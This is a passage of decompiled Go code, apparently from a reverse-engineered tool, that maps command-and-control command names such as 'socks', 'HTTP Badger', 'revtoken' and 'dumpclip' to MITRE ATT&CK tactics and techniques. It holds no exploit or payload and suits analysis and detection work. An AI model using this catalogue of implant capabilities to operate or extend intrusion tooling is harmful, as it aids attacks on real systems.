  `[1]interface {}` *v717; // [rsp+2B8h] [rbp-12E8h]
  `[1]interface {}` *v718; // [rsp+2C0h] [rbp-12E0h]
  `[1]interface {}` *v719; // [rsp+2C8h] [rbp-12D8h]
  `[1]interface {}` *v720; // [rsp+2D0h] [rbp-12D0h]
  `[1]interface {}` *v721; // [rsp+2D8h] [rbp-12C8h]
  `[1]interface {}` *v722; // [rsp+2E0h] [rbp-12C0h]
  `[1]interface {}` *v723; // [rsp+2E8h] [rbp-12B8h]
  `[1]interface {}` *v724; // [rsp+2F0h] [rbp-12B0h]
  `[1]interface {}` *v725; // [rsp+2F8h] [rbp-12A8h]
  `[1]interface {}` *v726; // [rsp+300h] [rbp-12A0h]
  `[1]interface {}` *v727; // [rsp+308h] [rbp-1298h]
  `[1]interface {}` *v728; // [rsp+310h] [rbp-1290h]
  `[1]interface {}` *`p_[1]interface {}`; // [rsp+318h] [rbp-1288h]
  __int64 v730; // [rsp+320h] [rbp-1280h]
  main.MitreStruct v731; // [rsp+328h] [rbp-1278h] BYREF
  main.MitreStruct v732; // [rsp+350h] [rbp-1250h] BYREF
  main.MitreStruct v733; // [rsp+378h] [rbp-1228h] BYREF
  main.MitreStruct v734; // [rsp+3A0h] [rbp-1200h] BYREF
  main.MitreStruct v735; // [rsp+3C8h] [rbp-11D8h] BYREF
  main.MitreStruct v736; // [rsp+3F0h] [rbp-11B0h] BYREF
  main.MitreStruct v737; // [rsp+418h] [rbp-1188h] BYREF
  main.MitreStruct v738; // [rsp+440h] [rbp-1160h] BYREF
  main.MitreStruct v739; // [rsp+468h] [rbp-1138h] BYREF
  main.MitreStruct v740; // [rsp+490h] [rbp-1110h] BYREF
  main.MitreStruct v741; // [rsp+4B8h] [rbp-10E8h] BYREF
  main.MitreStruct v742; // [rsp+4E0h] [rbp-10C0h] BYREF
  main.MitreStruct v743; // [rsp+508h] [rbp-1098h] BYREF
  main.MitreStruct v744; // [rsp+530h] [rbp-1070h] BYREF
  main.MitreStruct v745; // [rsp+558h] [rbp-1048h] BYREF
  main.MitreStruct v746; // [rsp+580h] [rbp-1020h] BYREF
  main.MitreStruct v747; // [rsp+5A8h] [rbp-FF8h] BYREF
  main.MitreStruct v748; // [rsp+5D0h] [rbp-FD0h] BYREF
  main.MitreStruct v749; // [rsp+5F8h] [rbp-FA8h] BYREF
  main.MitreStruct v750; // [rsp+620h] [rbp-F80h] BYREF
  main.MitreStruct v751; // [rsp+648h] [rbp-F58h] BYREF
  main.MitreStruct v752; // [rsp+670h] [rbp-F30h] BYREF
  main.MitreStruct v753; // [rsp+698h] [rbp-F08h] BYREF
  main.MitreStruct v754; // [rsp+6C0h] [rbp-EE0h] BYREF
  main.MitreStruct v755; // [rsp+6E8h] [rbp-EB8h] BYREF
  main.MitreStruct v756; // [rsp+710h] [rbp-E90h] BYREF
  main.MitreStruct v757; // [rsp+738h] [rbp-E68h] BYREF
  main.MitreStruct v758; // [rsp+760h] [rbp-E40h] BYREF
  main.MitreStruct v759; // [rsp+788h] [rbp-E18h] BYREF
  main.MitreStruct v760; // [rsp+7B0h] [rbp-DF0h] BYREF
  main.MitreStruct v761; // [rsp+7D8h] [rbp-DC8h] BYREF
  main.MitreStruct v762; // [rsp+800h] [rbp-DA0h] BYREF
  main.MitreStruct v763; // [rsp+828h] [rbp-D78h] BYREF
  main.MitreStruct v764; // [rsp+850h] [rbp-D50h] BYREF
  main.MitreStruct v765; // [rsp+878h] [rbp-D28h] BYREF
  main.MitreStruct v766; // [rsp+8A0h] [rbp-D00h] BYREF
  main.MitreStruct v767; // [rsp+8C8h] [rbp-CD8h] BYREF
  main.MitreStruct v768; // [rsp+8F0h] [rbp-CB0h] BYREF
  main.MitreStruct v769; // [rsp+918h] [rbp-C88h] BYREF
  main.MitreStruct v770; // [rsp+940h] [rbp-C60h] BYREF
  main.MitreStruct v771; // [rsp+968h] [rbp-C38h] BYREF
  main.MitreStruct v772; // [rsp+990h] [rbp-C10h] BYREF
  main.MitreStruct v773; // [rsp+9B8h] [rbp-BE8h] BYREF
  main.MitreStruct v774; // [rsp+9E0h] [rbp-BC0h] BYREF
  main.MitreStruct v775; // [rsp+A08h] [rbp-B98h] BYREF
  main.MitreStruct v776; // [rsp+A30h] [rbp-B70h] BYREF
  main.MitreStruct v777; // [rsp+A58h] [rbp-B48h] BYREF
  main.MitreStruct v778; // [rsp+A80h] [rbp-B20h] BYREF
  main.MitreStruct v779; // [rsp+AA8h] [rbp-AF8h] BYREF
  main.MitreStruct v780; // [rsp+AD0h] [rbp-AD0h] BYREF
  main.MitreStruct v781; // [rsp+AF8h] [rbp-AA8h] BYREF
  main.MitreStruct v782; // [rsp+B20h] [rbp-A80h] BYREF
  main.MitreStruct v783; // [rsp+B48h] [rbp-A58h] BYREF
  main.MitreStruct v784; // [rsp+B70h] [rbp-A30h] BYREF
  main.MitreStruct v785; // [rsp+B98h] [rbp-A08h] BYREF
  main.MitreStruct v786; // [rsp+BC0h] [rbp-9E0h] BYREF
  main.MitreStruct v787; // [rsp+BE8h] [rbp-9B8h] BYREF
  main.MitreStruct v788; // [rsp+C10h] [rbp-990h] BYREF
  main.MitreStruct v789; // [rsp+C38h] [rbp-968h] BYREF
  main.MitreStruct v790; // [rsp+C60h] [rbp-940h] BYREF
  main.MitreStruct v791; // [rsp+C88h] [rbp-918h] BYREF
  main.MitreStruct v792; // [rsp+CB0h] [rbp-8F0h] BYREF
  main.MitreStruct v793; // [rsp+CD8h] [rbp-8C8h] BYREF
  main.MitreStruct v794; // [rsp+D00h] [rbp-8A0h] BYREF
  main.MitreStruct v795; // [rsp+D28h] [rbp-878h] BYREF
  main.MitreStruct v796; // [rsp+D50h] [rbp-850h] BYREF
  main.MitreStruct v797; // [rsp+D78h] [rbp-828h] BYREF
  main.MitreStruct v798; // [rsp+DA0h] [rbp-800h] BYREF
  main.MitreStruct v799; // [rsp+DC8h] [rbp-7D8h] BYREF
  main.MitreStruct v800; // [rsp+DF0h] [rbp-7B0h] BYREF
  main.MitreStruct v801; // [rsp+E18h] [rbp-788h] BYREF
  main.MitreStruct v802; // [rsp+E40h] [rbp-760h] BYREF
  main.MitreStruct v803; // [rsp+E68h] [rbp-738h] BYREF
  main.MitreStruct v804; // [rsp+E90h] [rbp-710h] BYREF
  main.MitreStruct v805; // [rsp+EB8h] [rbp-6E8h] BYREF
  main.MitreStruct v806; // [rsp+EE0h] [rbp-6C0h] BYREF
  main.MitreStruct v807; // [rsp+F08h] [rbp-698h] BYREF
  main.MitreStruct v808; // [rsp+F30h] [rbp-670h] BYREF
  main.MitreStruct v809; // [rsp+F58h] [rbp-648h] BYREF
  main.MitreStruct v810; // [rsp+F80h] [rbp-620h] BYREF
  main.MitreStruct v811; // [rsp+FA8h] [rbp-5F8h] BYREF
  main.MitreStruct v812; // [rsp+FD0h] [rbp-5D0h] BYREF
  main.MitreStruct v813; // [rsp+FF8h] [rbp-5A8h] BYREF
  main.MitreStruct v814; // [rsp+1020h] [rbp-580h] BYREF
  main.MitreStruct v815; // [rsp+1048h] [rbp-558h] BYREF
  main.MitreStruct v816; // [rsp+1070h] [rbp-530h] BYREF
  main.MitreStruct v817; // [rsp+1098h] [rbp-508h] BYREF
  main.MitreStruct v818; // [rsp+10C0h] [rbp-4E0h] BYREF
  main.MitreStruct v819; // [rsp+10E8h] [rbp-4B8h] BYREF
  main.MitreStruct v820; // [rsp+1110h] [rbp-490h] BYREF
  main.MitreStruct v821; // [rsp+1138h] [rbp-468h] BYREF
  main.MitreStruct v822; // [rsp+1160h] [rbp-440h] BYREF
  main.MitreStruct v823; // [rsp+1188h] [rbp-418h] BYREF
  main.MitreStruct v824; // [rsp+11B0h] [rbp-3F0h] BYREF
  main.MitreStruct v825; // [rsp+11D8h] [rbp-3C8h] BYREF
  main.MitreStruct v826; // [rsp+1200h] [rbp-3A0h] BYREF
  main.MitreStruct v827; // [rsp+1228h] [rbp-378h] BYREF
  main.MitreStruct v828; // [rsp+1250h] [rbp-350h] BYREF
  main.MitreStruct v829; // [rsp+1278h] [rbp-328h] BYREF
  main.MitreStruct v830; // [rsp+12A0h] [rbp-300h] BYREF
  main.MitreStruct v831; // [rsp+12C8h] [rbp-2D8h] BYREF
  main.MitreStruct v832; // [rsp+12F0h] [rbp-2B0h] BYREF
  main.MitreStruct v833; // [rsp+1318h] [rbp-288h] BYREF
  main.MitreStruct v834; // [rsp+1340h] [rbp-260h] BYREF
  main.MitreStruct v835; // [rsp+1368h] [rbp-238h] BYREF
  main.MitreStruct v836; // [rsp+1390h] [rbp-210h] BYREF
  main.MitreStruct v837; // [rsp+13B8h] [rbp-1E8h] BYREF
  main.MitreStruct v838; // [rsp+13E0h] [rbp-1C0h] BYREF
  main.MitreStruct v839; // [rsp+1408h] [rbp-198h] BYREF
  main.MitreStruct v840; // [rsp+1430h] [rbp-170h] BYREF
  main.MitreStruct v841; // [rsp+1458h] [rbp-148h] BYREF
  main.MitreStruct v842; // [rsp+1480h] [rbp-120h] BYREF
  main.MitreStruct v843; // [rsp+14A8h] [rbp-F8h] BYREF
  main.MitreStruct v844; // [rsp+14D0h] [rbp-D0h] BYREF
  main.MitreStruct v845; // [rsp+14F8h] [rbp-A8h] BYREF
  main.MitreStruct v846; // [rsp+1520h] [rbp-80h] BYREF
  main.MitreStruct v847; // [rsp+1548h] [rbp-58h] BYREF
  main.MitreStruct v848; // [rsp+1570h] [rbp-30h] BYREF
  _UNKNOWN *retaddr; // [rsp+15A0h] [rbp+0h] BYREF
  `[1]interface {}` *v850; // 0:^20.8
  `[1]interface {}` *v851; // 0:^28.8
  `[2]interface {}` *v852; // 0:^30.8
  `[1]interface {}` *v853; // 0:^38.8
  `[3]interface {}` *`p_[3]interface {}`; // 0:^40.8
  `[1]interface {}` *v855; // 0:^48.8
  `[1]interface {}` *v856; // 0:^50.8
  `[1]interface {}` *v857; // 0:^58.8
  `[1]interface {}` *v858; // 0:^60.8
  `[1]interface {}` *v859; // 0:^68.8
  `[1]interface {}` *v860; // 0:^70.8
  `[1]interface {}` *v861; // 0:^78.8
  `[4]string` *`p_[4]string`; // 0:rax.8
  `[2]string` *`p_[2]string`; // 0:rax.8
  `[1]string` *`p_[1]string`; // 0:rax.8
  `[3]string` *`p_[3]string`; // 0:rax.8
  `[1]string` *v866; // 0:rax.8
  `[1]string` *v867; // 0:rax.8
  `[1]string` *v868; // 0:rax.8
  `[1]string` *v869; // 0:rax.8
  `[1]string` *v870; // 0:rax.8
  `[1]string` *v871; // 0:rax.8
  `[2]string` *v872; // 0:rax.8
  `[2]string` *v873; // 0:rax.8
  `[1]string` *v874; // 0:rax.8
  `[1]string` *v875; // 0:rax.8
  `[1]string` *v876; // 0:rax.8
  `[1]string` *v877; // 0:rax.8
  `[1]string` *v878; // 0:rax.8
  `[1]string` *v879; // 0:rax.8
  `[1]string` *v880; // 0:rax.8
  `[1]string` *v881; // 0:rax.8
  `[1]string` *v882; // 0:rax.8
  `[1]string` *v883; // 0:rax.8
  `[1]string` *v884; // 0:rax.8
  `[1]string` *v885; // 0:rax.8
  `[2]string` *v886; // 0:rax.8
  `[3]string` *v887; // 0:rax.8
  `[2]string` *v888; // 0:rax.8
  `[2]string` *v889; // 0:rax.8
  `[1]string` *v890; // 0:rax.8
  `[1]string` *v891; // 0:rax.8
  `[1]string` *v892; // 0:rax.8
  `[1]string` *v893; // 0:rax.8
  `[1]string` *v894; // 0:rax.8
  `[1]string` *v895; // 0:rax.8
  `[1]string` *v896; // 0:rax.8
  `[1]string` *v897; // 0:rax.8
  `[1]string` *v898; // 0:rax.8
  `[1]string` *v899; // 0:rax.8
  `[1]string` *v900; // 0:rax.8
  `[4]string` *v901; // 0:rax.8
  `[2]string` *v902; // 0:rax.8
  `[1]string` *v903; // 0:rax.8
  `[1]string` *v904; // 0:rax.8
  `[1]string` *v905; // 0:rax.8
  `[1]string` *v906; // 0:rax.8
  `[1]string` *v907; // 0:rax.8
  `[1]string` *v908; // 0:rax.8
  `[1]string` *v909; // 0:rax.8
  `[1]string` *v910; // 0:rax.8
  `[1]string` *v911; // 0:rax.8
  `[1]string` *v912; // 0:rax.8
  `[1]string` *v913; // 0:rax.8
  `[1]string` *v914; // 0:rax.8
  `[1]string` *v915; // 0:rax.8
  `[4]string` *v916; // 0:rax.8
  `[3]string` *v917; // 0:rax.8
  `[2]string` *v918; // 0:rax.8
  `[1]string` *v919; // 0:rax.8
  `[2]string` *v920; // 0:rax.8
  `[2]string` *v921; // 0:rax.8
  `[2]string` *v922; // 0:rax.8
  `[1]string` *v923; // 0:rax.8
  `[1]string` *v924; // 0:rax.8
  `[1]string` *v925; // 0:rax.8
  `[1]string` *v926; // 0:rax.8
  `[1]string` *v927; // 0:rax.8
  `[1]string` *v928; // 0:rax.8
  `[1]string` *v929; // 0:rax.8
  `[1]string` *v930; // 0:rax.8
  `[1]string` *v931; // 0:rax.8
  `[1]string` *v932; // 0:rax.8
  `[2]string` *v933; // 0:rax.8
  `[2]string` *v934; // 0:rax.8
  `[1]string` *v935; // 0:rax.8
  `[1]string` *v936; // 0:rax.8
  `[1]string` *v937; // 0:rax.8
  `[1]string` *v938; // 0:rax.8
  `[1]string` *v939; // 0:rax.8
  `[1]string` *v940; // 0:rax.8
  `[1]string` *v941; // 0:rax.8
  `[1]string` *v942; // 0:rax.8
  `[1]string` *v943; // 0:rax.8
  `[1]string` *v944; // 0:rax.8
  `[1]string` *v945; // 0:rax.8
  `[1]string` *v946; // 0:rax.8
  `[7]string` *`p_[7]string`; // 0:rax.8
  `[1]string` *v948; // 0:rax.8
  `[1]string` *v949; // 0:rax.8
  `[1]string` *v950; // 0:rax.8
  `[1]string` *v951; // 0:rax.8
  `[1]string` *v952; // 0:rax.8
  `[2]string` *v953; // 0:rax.8
  `[1]string` *v954; // 0:rax.8
  `[1]string` *v955; // 0:rax.8
  `[1]string` *v956; // 0:rax.8
  `[2]string` *v957; // 0:rax.8
  `[1]string` *v958; // 0:rax.8
  `[1]string` *v959; // 0:rax.8
  `[1]string` *v960; // 0:rax.8
  `[1]string` *v961; // 0:rax.8
  `[1]string` *v962; // 0:rax.8
  `[1]string` *v963; // 0:rax.8
  `[1]string` *v964; // 0:rax.8
  `[1]string` *v965; // 0:rax.8
  `[1]string` *v966; // 0:rax.8
  `[1]string` *v967; // 0:rax.8
  `[1]string` *v968; // 0:rax.8
  `[1]string` *v969; // 0:rax.8
  `[1]string` *v970; // 0:rax.8
  `[1]string` *v971; // 0:rax.8
  `[1]string` *v972; // 0:rax.8
  `[2]string` *v973; // 0:rax.8
  `[1]string` *v974; // 0:rax.8
  `[1]string` *v975; // 0:rax.8
  `[1]string` *v976; // 0:rax.8
  `[1]string` *v977; // 0:rax.8
  `[1]string` *v978; // 0:rax.8
  `[1]string` *v979; // 0:rax.8

  while ( (unsigned __int64)&retaddr < 0x1540 || (unsigned __int64)&v642 <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v730 = runtime.makemap(&`RTYPE_map[string][]interface {}`, 100, 0);
  memset(&v848.Technique, 0, sizeof(v848.Technique));
  v848.Tactic = sCommandAndCont;
  `p_[4]string` = (`[4]string` *)runtime.newobject(&`RTYPE_[4]string`);
  (*`p_[4]string`)[0].len = 24;
  (*`p_[4]string`)[0].str = (uint8 *)"Proxy (T1090 - 001, 002)";
  (*`p_[4]string`)[1].len = 30;
  (*`p_[4]string`)[1].str = (uint8 *)"Remote Access Software (T1219)";
  (*`p_[4]string`)[2].len = 26;
  (*`p_[4]string`)[2].str = (uint8 *)"Protocol Tunneling (T1572)";
  (*`p_[4]string`)[3].len = 38;
  (*`p_[4]string`)[3].str = (uint8 *)"Non-Application Layer Protocol (T1095)";
  v848.Technique.array = (string *)`p_[4]string`;
  v848.Technique.len = 4;
  v848.Technique.cap = 4;
  `p_[1]interface {}` = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v2 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v3 = (`interface {}` *)`p_[1]interface {}`;
  (*`p_[1]interface {}`)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v4 = runtime.gcWriteBarrier2();
    *v4 = (void *)v2;
    v4[1] = v3->data;
  }
  v3->data = (void *)v2;
  v5 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "socks", 5);
  v5[1] = (`interface {}` *)&unk_1;
  v5[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v7 = runtime.gcWriteBarrier2();
    v6 = (`interface {}` *)`p_[1]interface {}`;
    *v7 = `p_[1]interface {}`;
    v7[1] = *v5;
  }
  else
  {
    v6 = (`interface {}` *)`p_[1]interface {}`;
  }
  *v5 = v6;
  memset(&v843.Technique, 0, sizeof(v843.Technique));
  v843.Tactic = sCommandAndCont;
  `p_[2]string` = (`[2]string` *)runtime.newobject(&`RTYPE_[2]string`);
  (*`p_[2]string`)[0].len = 40;
  (*`p_[2]string`)[0].str = (uint8 *)"Application Layer Protocol (T1071 - 001)";
  (*`p_[2]string`)[1].len = 25;
  (*`p_[2]string`)[1].str = (uint8 *)"Encrypted Channel (T1573)";
  v843.Technique.array = (string *)`p_[2]string`;
  v843.Technique.len = 2;
  v843.Technique.cap = 2;
  v848 = v843;
  v728 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v8 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v9 = (`interface {}` *)v728;
  (*v728)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v10 = runtime.gcWriteBarrier2();
    *v10 = (void *)v8;
    v10[1] = v9->data;
  }
  v9->data = (void *)v8;
  v11 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "HTTP Badger", 11);
  v11[1] = (`interface {}` *)&unk_1;
  v11[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v13 = runtime.gcWriteBarrier2();
    v12 = (`interface {}` *)v728;
    *v13 = v728;
    v13[1] = *v11;
  }
  else
  {
    v12 = (`interface {}` *)v728;
  }
  *v11 = v12;
  memset(&v832.Technique, 0, sizeof(v832.Technique));
  v832.Tactic = sDiscoveryTa000;
  `p_[1]string` = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*`p_[1]string`)[0].len = 36;
  (*`p_[1]string`)[0].str = (uint8 *)"File and Directory Discovery (T1083)";
  v832.Technique.array = (string *)`p_[1]string`;
  v832.Technique.len = 1;
  v832.Technique.cap = 1;
  v848 = v832;
  v727 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v14 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v15 = (`interface {}` *)v727;
  (*v727)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v16 = runtime.gcWriteBarrier2();
    *v16 = (void *)v14;
    v16[1] = v15->data;
  }
  v15->data = (void *)v14;
  v17 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, &unk_84C174, 3);
  v17[1] = (`interface {}` *)&unk_1;
  v17[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v19 = runtime.gcWriteBarrier2();
    v18 = (`interface {}` *)v727;
    *v19 = v727;
    v19[1] = *v17;
  }
  else
  {
    v18 = (`interface {}` *)v727;
  }
  *v17 = v18;
  memset(&v820.Technique, 0, sizeof(v820.Technique));
  v820.Tactic = sDiscoveryTa000;
  `p_[3]string` = (`[3]string` *)runtime.newobject(&`RTYPE_[3]string`);
  (*`p_[3]string`)[0].len = 46;
  (*`p_[3]string`)[0].str = (uint8 *)"Permission Groups Discovery (T1069 - 001, 002)";
  (*`p_[3]string`)[1].len = 35;
  (*`p_[3]string`)[1].str = (uint8 *)"System Owner/User Discovery (T1033)";
  (*`p_[3]string`)[2].len = 36;
  (*`p_[3]string`)[2].str = (uint8 *)"Account Discovery (T1087 - 001, 002)";
  v820.Technique.array = (string *)`p_[3]string`;
  v820.Technique.len = 3;
  v820.Technique.cap = 3;
  v848 = v820;
  v726 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v20 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v21 = (`interface {}` *)v726;
  (*v726)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v22 = runtime.gcWriteBarrier2();
    *v22 = (void *)v20;
    v22[1] = v21->data;
  }
  v21->data = (void *)v20;
  v23 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "userinfo", 8);
  v23[1] = (`interface {}` *)&unk_1;
  v23[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v25 = runtime.gcWriteBarrier2();
    v24 = (`interface {}` *)v726;
    *v25 = v726;
    v25[1] = *v23;
  }
  else
  {
    v24 = (`interface {}` *)v726;
  }
  *v23 = v24;
  memset(&v807.Technique, 0, sizeof(v807.Technique));
  v807.Tactic = sImpactTa0040;
  v866 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v866)[0].len = 34;
  (*v866)[0].str = (uint8 *)"Endpoint Denial of Service (T1499)";
  v807.Technique.array = (string *)v866;
  v807.Technique.len = 1;
  v807.Technique.cap = 1;
  v848 = v807;
  v725 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v26 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v27 = (`interface {}` *)v725;
  (*v725)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v28 = runtime.gcWriteBarrier2();
    *v28 = (void *)v26;
    v28[1] = v27->data;
  }
  v27->data = (void *)v26;
  v29 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "lockws", 6);
  v29[1] = (`interface {}` *)&unk_1;
  v29[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v31 = runtime.gcWriteBarrier2();
    v30 = (`interface {}` *)v725;
    *v31 = v725;
    v31[1] = *v29;
  }
  else
  {
    v30 = (`interface {}` *)v725;
  }
  *v29 = v30;
  memset(&v795.Technique, 0, sizeof(v795.Technique));
  v795.Tactic = sDiscoveryTa000;
  v867 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v867)[0].len = 36;
  (*v867)[0].str = (uint8 *)"File and Directory Discovery (T1083)";
  v795.Technique.array = (string *)v867;
  v795.Technique.len = 1;
  v795.Technique.cap = 1;
  v848 = v795;
  v724 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v32 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v33 = (`interface {}` *)v724;
  (*v724)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v34 = runtime.gcWriteBarrier2();
    *v34 = (void *)v32;
    v34[1] = v33->data;
  }
  v33->data = (void *)v32;
  v35 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "lsdr", 4);
  v35[1] = (`interface {}` *)&unk_1;
  v35[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v37 = runtime.gcWriteBarrier2();
    v36 = (`interface {}` *)v724;
    *v37 = v724;
    v37[1] = *v35;
  }
  else
  {
    v36 = (`interface {}` *)v724;
  }
  *v35 = v36;
  memset(&v783.Technique, 0, sizeof(v783.Technique));
  v783.Tactic = sDiscoveryTa000;
  v868 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v868)[0].len = 36;
  (*v868)[0].str = (uint8 *)"System Information Discovery (T1082)";
  v783.Technique.array = (string *)v868;
  v783.Technique.len = 1;
  v783.Technique.cap = 1;
  v848 = v783;
  v723 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v38 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v39 = (`interface {}` *)v723;
  (*v723)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v40 = runtime.gcWriteBarrier2();
    *v40 = (void *)v38;
    v40[1] = v39->data;
  }
  v39->data = (void *)v38;
  v41 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "uptime", 6);
  v41[1] = (`interface {}` *)&unk_1;
  v41[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v43 = runtime.gcWriteBarrier2();
    v42 = (`interface {}` *)v723;
    *v43 = v723;
    v43[1] = *v41;
  }
  else
  {
    v42 = (`interface {}` *)v723;
  }
  *v41 = v42;
  memset(&v772.Technique, 0, sizeof(v772.Technique));
  v772.Tactic = sDiscoveryTa000;
  v869 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v869)[0].len = 36;
  (*v869)[0].str = (uint8 *)"System Information Discovery (T1082)";
  v772.Technique.array = (string *)v869;
  v772.Technique.len = 1;
  v772.Technique.cap = 1;
  v848 = v772;
  v722 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v44 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v45 = (`interface {}` *)v722;
  (*v722)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v46 = runtime.gcWriteBarrier2();
    *v46 = (void *)v44;
    v46[1] = v45->data;
  }
  v45->data = (void *)v44;
  v47 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "idletime", 8);
  v47[1] = (`interface {}` *)&unk_1;
  v47[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v49 = runtime.gcWriteBarrier2();
    v48 = (`interface {}` *)v722;
    *v49 = v722;
    v49[1] = *v47;
  }
  else
  {
    v48 = (`interface {}` *)v722;
  }
  *v47 = v48;
  memset(&v760.Technique, 0, sizeof(v760.Technique));
  v760.Tactic = sPrivilegeEscal;
  v870 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v870)[0].len = 39;
  (*v870)[0].str = (uint8 *)"Access Token Manipulation (T1134 - 001)";
  v760.Technique.array = (string *)v870;
  v760.Technique.len = 1;
  v760.Technique.cap = 1;
  v848 = v760;
  v721 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v50 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v51 = (`interface {}` *)v721;
  (*v721)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v52 = runtime.gcWriteBarrier2();
    *v52 = (void *)v50;
    v52[1] = v51->data;
  }
  v51->data = (void *)v50;
  v53 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "revtoken", 8);
  v53[1] = (`interface {}` *)&unk_1;
  v53[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v55 = runtime.gcWriteBarrier2();
    v54 = (`interface {}` *)v721;
    *v55 = v721;
    v55[1] = *v53;
  }
  else
  {
    v54 = (`interface {}` *)v721;
  }
  *v53 = v54;
  memset(&v749.Technique, 0, sizeof(v749.Technique));
  v749.Tactic = sCollectionTa00;
  v871 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v871)[0].len = 22;
  (*v871)[0].str = (uint8 *)"Clipboard Data (T1115)";
  v749.Technique.array = (string *)v871;
  v749.Technique.len = 1;
  v749.Technique.cap = 1;
  v848 = v749;
  v720 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v56 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v57 = (`interface {}` *)v720;
  (*v720)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v58 = runtime.gcWriteBarrier2();
    *v58 = (void *)v56;
    v58[1] = v57->data;
  }
  v57->data = (void *)v56;
  v59 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "dumpclip", 8);
  v59[1] = (`interface {}` *)&unk_1;
  v59[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v61 = runtime.gcWriteBarrier2();
    v60 = (`interface {}` *)v720;
    *v61 = v720;
    v61[1] = *v59;
  }
  else
  {
    v60 = (`interface {}` *)v720;
  }
  *v59 = v60;
  memset(&v738.Technique, 0, sizeof(v738.Technique));
  v738.Tactic = sCollectionTa00;
  v872 = (`[2]string` *)runtime.newobject(&`RTYPE_[2]string`);
  (*v872)[0].len = 26;
  (*v872)[0].str = (uint8 *)"Software Discovery (T1518)";
  (*v872)[1].len = 32;
  (*v872)[1].str = (uint8 *)"System Service Discovery (T1007)";
  v738.Technique.array = (string *)v872;
  v738.Technique.len = 2;
  v738.Technique.cap = 2;
  v848 = v738;
  v719 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v62 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v63 = (`interface {}` *)v719;
  (*v719)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v64 = runtime.gcWriteBarrier2();
    *v64 = (void *)v62;
    v64[1] = v63->data;
  }
  v63->data = (void *)v62;
  v65 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "drivers", 7);
  v65[1] = (`interface {}` *)&unk_1;
  v65[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v67 = runtime.gcWriteBarrier2();
